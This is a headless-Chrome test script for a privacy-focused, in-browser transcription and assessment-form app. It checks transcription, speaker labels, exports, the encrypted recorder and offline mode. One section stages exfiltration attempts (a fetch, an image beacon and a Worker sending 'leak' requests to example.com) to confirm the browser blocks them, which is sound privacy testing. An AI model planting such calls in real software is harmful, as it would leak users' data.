// End-to-end check in a real (headless) Chrome, run before every release.
// Uses only public-domain speech (JFK, 1961) and a made-up conversation spoken by
// computer voices. Never real recordings.
//
// It proves:
//   1. a WAV and a longer MP3 are transcribed correctly
//   2. two voices in a conversation are told apart and labelled
//   3. the app made no request to any other website while doing it
//   4. attempts to send data elsewhere are blocked by the browser
//   5. the built-in recorder saves safely (encrypted, survives a crash, deletes cleanly)
//   6. it still works with the network switched off
//   7. the college form: rows, encrypted draft saving, reopening, PDF and deleting
//
// TEST_MODEL picks the quality setting. TEST_SCOPE=basic runs only part 1 (used for the
// large "Most accurate" model to keep the build quick).
import puppeteer from 'puppeteer-core';
import { createServer } from 'node:http';
import { readFile } from 'node:fs/promises';
import { existsSync, readFileSync } from 'node:fs';
import { extname, join, normalize } from 'node:path';

const root = new URL('..', import.meta.url).pathname;
const dist = join(root, 'dist');
const BASIC = process.env.TEST_SCOPE === 'basic';
const PREFIX = '/session-transcriber/'; // mimic GitHub Pages serving from a sub-folder
const TYPES = {
  '.html': 'text/html; charset=utf-8', '.js': 'text/javascript', '.mjs': 'text/javascript', '.css': 'text/css',
  '.json': 'application/json', '.webmanifest': 'application/manifest+json', '.wasm': 'application/wasm',
  '.svg': 'image/svg+xml', '.png': 'image/png', '.onnx': 'application/octet-stream', '.txt': 'text/plain', '.woff2': 'font/woff2',
};

const server = createServer(async (req, res) => {
  const path = decodeURIComponent(new URL(req.url, 'http://x').pathname);
  if (!path.startsWith(PREFIX)) { res.writeHead(404).end(); return; }
  let rel = normalize(path.slice(PREFIX.length));
  if (rel === '.' || rel === '') rel = 'index.html';
  if (rel.startsWith('..')) { res.writeHead(403).end(); return; }
  try {
    const body = await readFile(join(dist, rel));
    res.writeHead(200, { 'Content-Type': TYPES[extname(rel)] || 'application/octet-stream', 'Cache-Control': 'max-age=600' }).end(body);
  } catch (_) { res.writeHead(404).end(); }
});
await new Promise((r) => server.listen(0, '127.0.0.1', r));
const origin = `http://127.0.0.1:${server.address().port}`;
const url = origin + PREFIX;

const chrome = process.env.CHROME_PATH || ['/usr/bin/google-chrome', '/usr/bin/google-chrome-stable', '/usr/bin/chromium-browser', '/usr/bin/chromium'].find(existsSync);
// protocolTimeout: one browser command (such as waiting for a transcript) may take longer than
// puppeteer's default 3 minutes when the large "Most accurate" model loads on a slow build machine.
const browser = await puppeteer.launch({ executablePath: chrome, headless: true, protocolTimeout: 1800000, args: [
  '--no-sandbox',
  '--use-fake-ui-for-media-stream', // auto-allow the microphone
  '--use-fake-device-for-media-stream',
  `--use-file-for-fake-audio-capture=${join(root, 'tests/jfk.wav')}`, // the 'microphone' plays the JFK clip on a loop
] });
const page = await browser.newPage();
await page.setViewport({ width: 1100, height: 900 });
const foreign = [];
const failed = [];
const logs = [];
page.on('request', (r) => { const u = r.url(); if (!u.startsWith(origin) && !u.startsWith('blob:') && !u.startsWith('data:')) foreign.push(u); });
page.on('requestfailed', (r) => failed.push(`${r.url()} (${r.failure()?.errorText})`));
page.on('console', (m) => logs.push(`[${m.type()}] ${m.text()}`));
page.on('pageerror', (e) => logs.push(`[pageerror] ${e.message}`));
page.on('dialog', (d) => d.accept());

// The player bar is fixed to the bottom of the window: scroll each button to the middle
// first so a click never lands on the bar instead.
const rawClick = page.click.bind(page);
page.click = async (selector, options) => {
  await page.$eval(selector, (e) => e.scrollIntoView({ block: 'center', behavior: 'instant' })).catch(() => {});
  return rawClick(selector, options);
};
const clickHandle = async (h) => { await h.evaluate((e) => e.scrollIntoView({ block: 'center', behavior: 'instant' })); await h.click(); };
const results = [];
const check = (name, ok, detail = '') => { results.push({ name, ok }); console.log(`${ok ? 'PASS' : 'FAIL'}  ${name}${detail ? '  — ' + detail : ''}`); };
// Strip times and punctuation, join lines: models differ on small words ("ask"/"asked") and line breaks.
const plain = (s) => s.replace(/^\[[\d:]+\] /gm, ' ').toLowerCase().replace(/[^a-z ]+/g, ' ').replace(/\s+/g, ' ');
const KEY = 'what your country can do for you';
// Live microphone audio is lower quality, so a small model can mishear a word or two.
const heard = (s) => /can do for (you|your country)/.test(plain(s));

async function ready() {
  await page.waitForFunction(() => !document.getElementById('step-file').hidden, { timeout: 180000 });
}
async function pickModel() {
  if (!process.env.TEST_MODEL) return;
  await page.click(`input[name="model"][value="${process.env.TEST_MODEL}"]`);
}
/** The transcript as shown on screen: rows of { t, end, who, text, check }. */
const rows = () => page.$$eval('#turns .turn', (els) => els.map((el) => ({
  t: Number(el.dataset.t),
  end: Number(el.dataset.end),
  who: el.querySelector('.turn-who')?.selectedOptions[0]?.textContent ?? '',
  text: el.querySelector('.turn-text').textContent,
  check: !el.querySelector('.turn-check').hidden,
})));
const asText = (list) => list.map((r) => `[${String(Math.floor(r.t / 60)).padStart(2, '0')}:${String(Math.floor(r.t % 60)).padStart(2, '0')}] ${r.who ? r.who + ': ' : ''}${r.text}`).join('\n');

async function transcribeLoaded() {
  const t0 = Date.now();
  await page.click('#start');
  await page.waitForFunction(() => {
    const s = document.getElementById('status').textContent;
    return s.startsWith('Finished') || !document.getElementById('error').hidden;
  }, { timeout: 1500000 });
  const error = await page.$eval('#error', (e) => (e.hidden ? '' : e.textContent));
  if (error) throw new Error(`App showed an error: ${error}`);
  const list = await rows();
  return { rows: list, text: asText(list), seconds: (Date.now() - t0) / 1000 };
}
async function transcribe(file) {
  const input = await page.$('#file');
  await input.uploadFile(join(root, 'tests', file));
  await page.waitForFunction(() => !document.getElementById('start').disabled);
  return transcribeLoaded();
}

let exit = 1;
try {
  await page.goto(url, { waitUntil: 'load' });
  await ready();
  await pickModel();
  const info = await page.evaluate(() => ({ isolated: self.crossOriginIsolated, controlled: !!navigator.serviceWorker.controller, cores: navigator.hardwareConcurrency }));
  check('service worker in control', info.controlled);
  check('multi-core mode available (cross-origin isolated)', info.isolated, `${info.cores} cores`);

  // ---- 1. plain transcription ----
  const short = await transcribe('jfk.wav');
  console.log('--- jfk.wav ---\n' + short.text);
  check('WAV transcribed correctly', plain(short.text).includes(KEY), `${short.seconds.toFixed(1)} s for 11 s of audio`);
  check('one voice is not split into two people', new Set(short.rows.map((r) => r.who)).size === 1, [...new Set(short.rows.map((r) => r.who))].join(', '));

  const long = await transcribe('long.mp3');
  console.log('--- long.mp3 ---\n' + long.text);
  const hits = plain(long.text).split(KEY).length - 1;
  check('88-second stereo MP3 transcribed across several sections', hits >= 7, `${hits}/8 repeats found, ${long.seconds.toFixed(1)} s for 88 s of audio`);
  const starts = long.rows.map((r) => r.t);
  check('times increase and reach the end of the recording', starts.every((v, i) => i === 0 || v >= starts[i - 1]) && Math.max(...long.rows.map((r) => r.end)) >= 80, `last line ends at ${Math.max(...long.rows.map((r) => r.end)).toFixed(0)} s`);

  if (!BASIC) {
    // ---- 2. two voices ----
    const truth = JSON.parse(readFileSync(join(root, 'tests/dialogue.json'), 'utf8'));
    const talk = await transcribe('dialogue.mp3');
    console.log('--- dialogue.mp3 ---\n' + talk.text);
    const names = [...new Set(talk.rows.map((r) => r.who))];
    check('two people found in the conversation', names.length === 2 && names.includes('Helper') && names.includes('Helpee'), names.join(', '));
    // Score: for each line on screen, who was really talking for most of it?
    let right = 0;
    let total = 0;
    for (const r of talk.rows) {
      const share = { A: 0, B: 0 };
      for (const t of truth) share[t.speaker] += Math.max(0, Math.min(r.end, t.end) - Math.max(r.t, t.start));
      if (share.A + share.B <= 0) continue;
      const real = share.A >= share.B ? 'Helper' : 'Helpee'; // voice A opens the session
      const weight = r.text.length;
      total += weight;
      if (r.who === real) right += weight;
    }
    const accuracy = total ? right / total : 0;
    check('lines are labelled with the right person', accuracy >= 0.9, `${(accuracy * 100).toFixed(0)}% of the text, ${talk.rows.length} lines, ${talk.rows.filter((r) => r.check).length} marked to check, ${talk.seconds.toFixed(1)} s for 120 s of audio`);
    check('first speaker gets the first name', talk.rows[0]?.who === 'Helper', talk.rows[0]?.who);

    // Swapping names in "Check who is who" relabels every line.
    await page.select('#who .who-line select', '1');
    const swapped = await rows();
    check('swapping who is who relabels the whole transcript', swapped[0].who === 'Helpee' && swapped.every((r, i) => r.who !== talk.rows[i].who));
    // Renaming a person updates the labels.
    await page.$eval('#people-list input', (i) => { i.value = 'FR'; i.dispatchEvent(new Event('input', { bubbles: true })); });
    const renamed = await rows();
    check('renaming a person updates the labels', renamed.some((r) => r.who === 'FR') && !renamed.some((r) => r.who === 'Helper'));
    await page.$eval('#people-list input', (i) => { i.value = 'Helper'; i.dispatchEvent(new Event('input', { bubbles: true })); });
    // Enter splits a line; the second half goes to the other person.
    const before = swapped.length;
    await page.evaluate(() => {
      const el = [...document.querySelectorAll('#turns .turn-text')].find((e) => e.textContent.length > 40);
      el.focus();
      const range = document.createRange();
      range.setStart(el.firstChild, el.textContent.indexOf(' ', 15) + 1);
      range.collapse(true);
      const sel = getSelection();
      sel.removeAllRanges();
      sel.addRange(range);
    });
    await page.keyboard.press('Enter');
    check('Enter splits a line in two', (await rows()).length === before + 1);
    await page.keyboard.press('Backspace');
    check('Backspace at the start joins it back', (await rows()).length === before);
    // Undo / redo: the join, then the split, then typing.
    await page.keyboard.down('Control'); await page.keyboard.press('z'); await page.keyboard.up('Control');
    check('Ctrl+Z undoes the join', (await rows()).length === before + 1);
    await page.click('#undo');
    check('Undo button undoes the split', (await rows()).length === before);
    await page.click('#redo');
    check('Redo puts the split back', (await rows()).length === before + 1);
    await page.click('#undo');
    const firstText = await page.$eval('#turns .turn-text', (e) => e.textContent);
    await page.click('#turns .turn-text');
    await page.keyboard.press('End');
    await page.keyboard.type(' extra words', { delay: 20 });
    await page.keyboard.down('Control'); await page.keyboard.press('z'); await page.keyboard.up('Control');
    check('Ctrl+Z undoes typing', (await page.$eval('#turns .turn-text', (e) => e.textContent)) === firstText);
    await page.keyboard.down('Control'); await page.keyboard.press('y'); await page.keyboard.up('Control');
    check('Ctrl+Y redoes typing', (await page.$eval('#turns .turn-text', (e) => e.textContent)).includes('extra words'));
    await page.click('#undo');
    // PDF export, made on the device.
    const pdf = await page.evaluate(async () => {
      const { makePdf } = await import('./pdf.js');
      const bytes = await makePdf({ lines: [{ time: 0, person: 0, name: 'Helper', text: 'Hello there.' }, { time: 4, person: 1, name: 'Helpee', text: 'Hi. '.repeat(900) }], labelled: true, names: ['Helper', 'Helpee'], showTimes: true, recording: 'test', footerName: 'Test Name' });
      return { size: bytes.length, head: String.fromCharCode(...bytes.slice(0, 5)) };
    });
    check('a PDF is made on the device', pdf.head === '%PDF-' && pdf.size > 20000, `${Math.round(pdf.size / 1024)} KB`);
    const formPdf = await page.evaluate(async () => {
      const { makeFormPdf } = await import('./pdf.js');
      const rows = [{ lines: [{ person: 0, name: 'Helper', text: 'Hello there.' }], comment: 'First thoughts.' }, { lines: [{ person: 1, name: 'Helpee', text: 'Hi. '.repeat(400) }, { person: 0, name: 'Helper', text: 'Go on.' }], comment: 'Long. '.repeat(600) }];
      const bytes = await makeFormPdf({ title: 'CSK – L2 Recorded Skills Transcript', candidate: 'Test Name', tutor: 'Test Tutor', rows });
      return { size: bytes.length, head: String.fromCharCode(...bytes.slice(0, 5)) };
    });
    check('a college form PDF is made on the device', formPdf.head === '%PDF-' && formPdf.size > 20000, `${Math.round(formPdf.size / 1024)} KB`);
    const formDocx = await page.evaluate(async () => {
      const { makeFormDocx } = await import('./docx-form.js');
      const rows = [{ lines: [{ person: 0, name: 'Helper', text: 'Hello there.' }], comment: 'First thoughts.\nSecond paragraph.' }, { lines: [{ person: 1, name: 'Helpee', text: 'Hi. '.repeat(400) }], comment: '' }];
      const blob = await makeFormDocx({ title: 'CSK – L2 Recorded Skills Transcript', candidate: 'Test Name', tutor: 'Test Tutor', rows });
      const bytes = new Uint8Array(await blob.arrayBuffer());
      const text = new TextDecoder('latin1').decode(bytes);
      return { size: bytes.length, zip: bytes[0] === 0x50 && bytes[1] === 0x4b, hasDoc: text.includes('word/document.xml') };
    });
    check('an assessor feedback form Word document is made on the device', formDocx.zip && formDocx.hasDoc && formDocx.size > 4000, `${Math.round(formDocx.size / 1024)} KB`);
    await page.click('#save-pdf');
    await page.waitForFunction(() => /PDF saved/.test(document.getElementById('saved').textContent) || !document.getElementById('error').hidden, { timeout: 30000 });
    check('Save as PDF works from the transcript', /PDF saved/.test(await page.$eval('#saved', (e) => e.textContent)), await page.$eval('#error', (e) => (e.hidden ? '' : e.textContent)));
    await page.$eval('#clear', (b) => b.click());

    // ---- audio settings ----
    await page.click('#audio-open');
    await page.waitForFunction(() => document.querySelectorAll('#set-out option').length >= 2 && document.querySelectorAll('#set-mic option').length >= 2, { timeout: 15000 });
    const devices = await page.evaluate(() => ({ outs: [...document.querySelectorAll('#set-out option')].map((o) => o.textContent), mics: [...document.querySelectorAll('#set-mic option')].map((o) => o.textContent) }));
    check('audio settings list the speakers and microphones', devices.outs.length >= 2 && devices.mics.length >= 2, `${devices.outs.length} outputs, ${devices.mics.length} microphones`);
    const outValue = await page.$eval('#set-out', (s) => s.options[s.options.length - 1].value);
    await page.select('#set-out', outValue);
    await (await page.$('#file')).uploadFile(join(root, 'tests', 'jfk.wav'));
    await page.waitForFunction((v) => document.getElementById('player').sinkId === v, { timeout: 10000 }, outValue).catch(() => {});
    check('chosen headphones or speakers are used for playback', (await page.$eval('#player', (p) => p.sinkId)) === outValue);
    const micValue = await page.$eval('#set-mic', (s) => s.options[s.options.length - 1].value);
    await page.select('#set-mic', micValue);
    check('chosen microphone carries over to the recorder', (await page.$eval('#mic', (s) => s.value)) === micValue);
    await page.select('#set-mic', '');
    await page.select('#set-out', '');
    await page.click('#audio-close');
    await page.$eval('#clear', (b) => b.click());
    await page.evaluate(() => { localStorage.clear(); });

    // ---- 3 & 4. nothing leaves the device ----
    const blocked = await page.evaluate(async () => {
      const out = {};
      try { await fetch('https://example.com/?leak=1', { mode: 'no-cors' }); out.fetch = 'SENT'; } catch (_) { out.fetch = 'blocked'; }
      out.beacon = await new Promise((resolve) => { const i = new Image(); i.onload = () => resolve('SENT'); i.onerror = () => resolve('blocked'); i.src = 'https://example.com/pixel.png?leak=1'; });
      try {
        const w = new Worker(URL.createObjectURL(new Blob(["fetch('https://example.com/?leak=2',{mode:'no-cors'}).then(()=>postMessage('SENT'),()=>postMessage('blocked'))"], { type: 'text/javascript' })));
        out.worker = await new Promise((resolve) => { w.onmessage = (e) => resolve(e.data); w.onerror = () => resolve('blocked'); });
      } catch (_) { out.worker = 'blocked'; }
      out.storage = { local: localStorage.length, idb: (await indexedDB.databases?.())?.length ?? 0 };
      return out;
    });
    check('sending data to another website is blocked (fetch, image, worker)', blocked.fetch === 'blocked' && blocked.beacon === 'blocked' && blocked.worker === 'blocked', JSON.stringify(blocked));
    check('nothing written to browser storage', blocked.storage.local === 0 && blocked.storage.idb === 0);
    const leaked = foreign.filter((u) => !u.startsWith('https://example.com/'));
    check('app itself contacted no other website', leaked.length === 0, leaked.join(', '));

    // ---- 5. built-in recorder (fake microphone plays the JFK clip on a loop) ----
    const keptCount = () => page.evaluate(async () => {
      const dbs = (await indexedDB.databases()).map((d) => d.name);
      if (!dbs.includes('st-recorder')) return { sessions: 0, chunks: 0 };
      const db = await new Promise((r) => { const q = indexedDB.open('st-recorder'); q.onsuccess = () => r(q.result); });
      const count = (s) => new Promise((r) => { const q = db.transaction(s).objectStore(s).count(); q.onsuccess = () => r(q.result); });
      const out = { sessions: await count('sessions'), chunks: await count('chunks') };
      const first = await new Promise((r) => { const q = db.transaction('chunks').objectStore('chunks').openCursor(); q.onsuccess = () => r(q.result?.value); });
      if (first) {
        const head = new Uint8Array(first.data.slice(0, 4));
        out.plainAudioHeader = head[0] === 0x1a && head[1] === 0x45 && head[2] === 0xdf && head[3] === 0xa3; // WebM signature
      }
      db.close();
      return out;
    });
    const recordFor = async (seconds) => {
      await page.click('#rec-open');
      await page.waitForFunction(() => !document.getElementById('rec-start').disabled, { timeout: 15000 });
      await page.click('#rec-start');
      await page.waitForFunction(() => !document.getElementById('rec-stop').hidden, { timeout: 15000 });
      await new Promise((r) => setTimeout(r, seconds * 1000));
    };

    // Crash part-way: leave the page while recording, come back, recover it.
    await recordFor(14);
    const midway = await keptCount();
    check('recording is saved to the device while it records', midway.sessions === 1 && midway.chunks >= 2, JSON.stringify(midway));
    check('saved recording pieces are encrypted', midway.plainAudioHeader === false);
    const awake = await page.evaluate(async () => { const l = await navigator.wakeLock.request('screen'); const ok = !l.released; await l.release(); return ok; }).catch(() => 'unsupported');
    check('screen wake lock available', awake === true || awake === 'unsupported', String(awake));
    await page.goto(url, { waitUntil: 'load' });
    await ready();
    await pickModel();
    check('after a crash the recording is offered back', (await page.$$eval('#kept-list li', (lis) => lis.length)) === 1);
    await page.click('#kept-list li button'); // Open
    await page.waitForFunction(() => !document.getElementById('start').disabled);
    const recovered = await transcribeLoaded();
    check('recovered recording transcribes', heard(recovered.text), recovered.text.split('\n')[0]);
    await page.click('#rec-delete');
    await page.waitForFunction(() => document.getElementById('kept').hidden);

    // Normal recording with a pause, then stop and transcribe.
    await recordFor(12);
    await page.click('#rec-pause');
    await new Promise((r) => setTimeout(r, 3000));
    await page.click('#rec-pause');
    await new Promise((r) => setTimeout(r, 12000));
    await page.click('#rec-stop');
    await page.waitForFunction(() => !document.getElementById('rec-actions').hidden, { timeout: 30000 });
    const recInfo = await page.$eval('#file-info', (e) => e.textContent);
    const secs = (recInfo.match(/\((\d\d):(\d\d)\)/) || []).slice(1).map(Number);
    const length = secs.length ? secs[0] * 60 + secs[1] : -1;
    check('timer excludes the pause', length >= 22 && length <= 27, recInfo);
    const recorded = await transcribeLoaded();
    check('recording made in the app transcribes', heard(recorded.text), `${recorded.seconds.toFixed(1)} s`);
    // Save recording as MP3: made on the device, a real MP3 of the right length.
    await page.click('#rec-save');
    await page.waitForFunction(() => /saved as an MP3|could not/.test(document.querySelector('#rec-actions .hint').textContent), { timeout: 120000 });
    check('Save recording as MP3 works', /saved as an MP3/.test(await page.$eval('#rec-actions .hint', (e) => e.textContent)), await page.$eval('#rec-actions .hint', (e) => e.textContent));
    const mp3 = await page.evaluate(async () => {
      const blob = await (await fetch(document.getElementById('player').src)).blob();
      const { toMp3 } = await import('./mp3.js');
      const out = await toMp3(blob);
      const head = new Uint8Array(await out.slice(0, 2).arrayBuffer());
      const back = await new OfflineAudioContext(1, 1, 44100).decodeAudioData(await out.arrayBuffer());
      return { size: out.size, sync: head[0] === 0xff && (head[1] & 0xe0) === 0xe0, seconds: back.duration };
    });
    check('the MP3 is valid and the full length', mp3.sync && Math.abs(mp3.seconds - length) <= 2, `${Math.round(mp3.size / 1024)} KB, ${mp3.seconds.toFixed(1)} s`);
    await page.click('#rec-delete');
    await page.waitForFunction(() => document.getElementById('kept').hidden);
    const after = await keptCount();
    check('deleting leaves nothing stored', after.sessions === 0 && after.chunks === 0, JSON.stringify(after));

    // ---- 6. offline ----
    await page.setOfflineMode(true);
    await page.goto(url, { waitUntil: 'load' }); // fresh visit with no network
    await ready();
    await pickModel();
    const offline = await transcribe('dialogue.mp3');
    check('works with the network switched off, speaker labels included', plain(offline.text).includes('one box') && new Set(offline.rows.map((r) => r.who)).size === 2, `${offline.seconds.toFixed(1)} s`);

    // ---- 7. college form (still offline) ----
    await page.click('#go-form');
    check('step 4 opens as its own page', await page.evaluate(() => getComputedStyle(document.getElementById('step-out')).display === 'none' && getComputedStyle(document.getElementById('step-form')).display !== 'none'));
    await page.goBack();
    check("the browser's Back button returns to the transcript", await page.evaluate(() => getComputedStyle(document.getElementById('step-out')).display !== 'none' && getComputedStyle(document.getElementById('step-form')).display === 'none'));
    await page.click('#go-form');
    await page.click('#form-begin');
    await page.waitForFunction(() => !document.getElementById('form-body').hidden);
    const formRows = () => page.$$eval('#form-rows .frow:not(.fhead)', (els) => els.map((el) => ({
      who: [...el.querySelectorAll('.fwho')].map((w) => w.textContent.replace(':', '')),
      comment: el.querySelector('textarea').value,
    })));
    let frows = await formRows();
    check('college form: a new row starts after each Helper line', frows.length >= 2 && frows.slice(0, -1).every((r) => r.who[r.who.length - 1] === 'Helper'), `${frows.length} rows`);
    const NOTE = 'Zebra reflection about my open question';
    await page.type('#form-rows textarea', NOTE, { delay: 5 });
    await page.waitForFunction(() => /Saved on this device/.test(document.getElementById('form-status').textContent), { timeout: 10000 });
    const draftStore = await page.evaluate(async (note) => {
      const db = await new Promise((r) => { const q = indexedDB.open('st-recorder'); q.onsuccess = () => r(q.result); });
      const all = await new Promise((r) => { const q = db.transaction('drafts').objectStore('drafts').getAll(); q.onsuccess = () => r(q.result); });
      db.close();
      const text = all.map((d) => new TextDecoder().decode(new Uint8Array(d.data)) + JSON.stringify(d.label)).join('');
      return { count: all.length, plain: text.includes(note) || text.includes('one box') };
    }, NOTE);
    check('college form is saved on the device, encrypted', draftStore.count === 1 && !draftStore.plain, JSON.stringify(draftStore));
    await page.click('#form-rows .frow:nth-child(3) .fjoin');
    frows = await formRows();
    check('Join with row above keeps the commentary', frows[0].comment.includes(NOTE));
    // Player bar on the form page: ▶ beside a line plays, the bar pauses, hides and shows.
    const shown = (id) => page.$eval(id, (e) => !e.hidden && getComputedStyle(e).display !== 'none');
    check('player bar shows on the assessor feedback form page', await shown('#dock') && await shown('#dock-controls'));
    await clickHandle((await page.$$('#form-rows .fline .ftime'))[1]);
    await page.waitForFunction(() => { const p = document.getElementById('player'); return !p.paused && p.currentTime > 0.5; }, { timeout: 10000 }).catch(() => {});
    check('▶ beside a form line plays the recording', await page.$eval('#player', (p) => !p.paused && p.currentTime > 0.5), await page.$eval('#dock-time', (e) => e.textContent));
    await page.waitForSelector('.playing-line', { timeout: 5000 }).catch(() => {});
    check('the line being played is highlighted', (await page.$$('.playing-line')).length >= 1);
    await page.click('#dock-play');
    check('Pause in the player bar pauses', await page.$eval('#player', (p) => p.paused));
    await page.click('#dock-hide');
    check('player bar hides to a small button', !(await shown('#dock')) && await shown('#dock-show'));
    await page.click('#form-rows .fline .ftime');
    await page.waitForFunction(() => !document.getElementById('player').paused, { timeout: 10000 }).catch(() => {});
    check('▶ still plays with the player bar hidden', await page.$eval('#player', (p) => !p.paused));
    await page.click('#dock-show');
    check('player bar comes back', await shown('#dock') && !(await shown('#dock-show')));
    await page.click('#dock-play');
    // Date box and file names taken from the title and date.
    check('date box is filled in as DD.MM.YYYY', /^\d{2}\.\d{2}\.\d{4}$/.test(await page.$eval('#f-date', (e) => e.value)), await page.$eval('#f-date', (e) => e.value));
    const setDate = async (v) => { await page.$eval('#f-date', (e) => { e.value = ''; }); await page.type('#f-date', v); await page.$eval('#f-date', (e) => e.dispatchEvent(new Event('change'))); };
    await setDate('03/13/2026');
    check('an impossible date is pointed out', (await page.$eval('#f-date-note', (e) => e.textContent)).length > 0);
    await setDate('13/03/2026');
    check('slashes become dots in the date', (await page.$eval('#f-date', (e) => e.value)) === '13.03.2026' && !(await page.$eval('#f-date-note', (e) => e.textContent)));
    await page.$eval('#f-title', (e) => { e.value = 'Skills practice: week 3'; e.dispatchEvent(new Event('change')); });
    await page.evaluate(() => {
      window.__names = [];
      const orig = HTMLAnchorElement.prototype.click;
      HTMLAnchorElement.prototype.click = function () { if (this.download) window.__names.push(this.download); return orig.call(this); };
    });
    await page.click('#form-pdf');
    await page.waitForFunction(() => /PDF saved|could not/.test(document.getElementById('form-status').textContent), { timeout: 30000 });
    check('Save college form as PDF works', /PDF saved/.test(await page.$eval('#form-status', (e) => e.textContent)), await page.$eval('#form-status', (e) => e.textContent));
    await page.click('#form-docx');
    await page.waitForFunction(() => /Word document saved|could not/.test(document.getElementById('form-status').textContent), { timeout: 30000 });
    check('Save as Word document works (offline)', /Word document saved/.test(await page.$eval('#form-status', (e) => e.textContent)), await page.$eval('#form-status', (e) => e.textContent));
    const saved = await page.evaluate(() => window.__names);
    check('saved files are named from the title and date', saved[0] === 'Skills practice- week 3 13.03.2026.pdf' && saved[1] === 'Skills practice- week 3 13.03.2026.docx', saved.join(' | '));
    await new Promise((r) => setTimeout(r, 1200));
    await page.goto(url, { waitUntil: 'load' });
    await ready();
    check('college form is offered back after closing the app', (await page.$$eval('#drafts-list li', (lis) => lis.length)) === 1);
    await page.click('#drafts-list li button');
    await page.waitForFunction(() => !document.getElementById('form-body').hidden);
    frows = await formRows();
    check('reopened college form has the commentary and rows', frows[0].comment.includes(NOTE) && (await page.$$eval('#turns .turn', (t) => t.length)) > 2);
    check('reopened form keeps its title and date', (await page.$eval('#f-date', (e) => e.value)) === '13.03.2026' && (await page.$eval('#f-title', (e) => e.value)) === 'Skills practice: week 3');
    check('reopened form without its audio says so in the player bar', await shown('#dock-none'));
    await (await page.$('#file')).uploadFile(join(root, 'tests', 'dialogue.mp3'));
    await page.waitForFunction(() => !document.getElementById('dock-controls').hidden, { timeout: 10000 }).catch(() => {});
    await page.click('#form-rows .fline .ftime');
    await page.waitForFunction(() => !document.getElementById('player').paused, { timeout: 10000 }).catch(() => {});
    check('choosing the file again from step 4 brings ▶ back, form still open', await page.$eval('#player', (p) => !p.paused) && !(await page.$eval('#form-body', (e) => e.hidden)));
    await page.click('#dock-play');
    await page.click('#form-delete');
    await page.waitForFunction(() => !document.getElementById('form-start').hidden);
    const draftsLeft = await page.evaluate(async () => (await (await import('./drafts.js')).listDrafts()).length);
    check('deleting the college form leaves nothing stored', draftsLeft === 0, String(draftsLeft));
  }

  exit = results.every((r) => r.ok) ? 0 : 1;
} catch (err) {
  console.log('FAIL  test run stopped:', err.message);
  console.log(logs.slice(-25).join('\n'));
  console.log('failed requests:', failed.slice(-10).join('\n'));
} finally {
  await browser.close();
  server.close();
}
console.log(exit === 0 ? '\nAll checks passed.' : '\nSome checks FAILED.');
process.exit(exit);
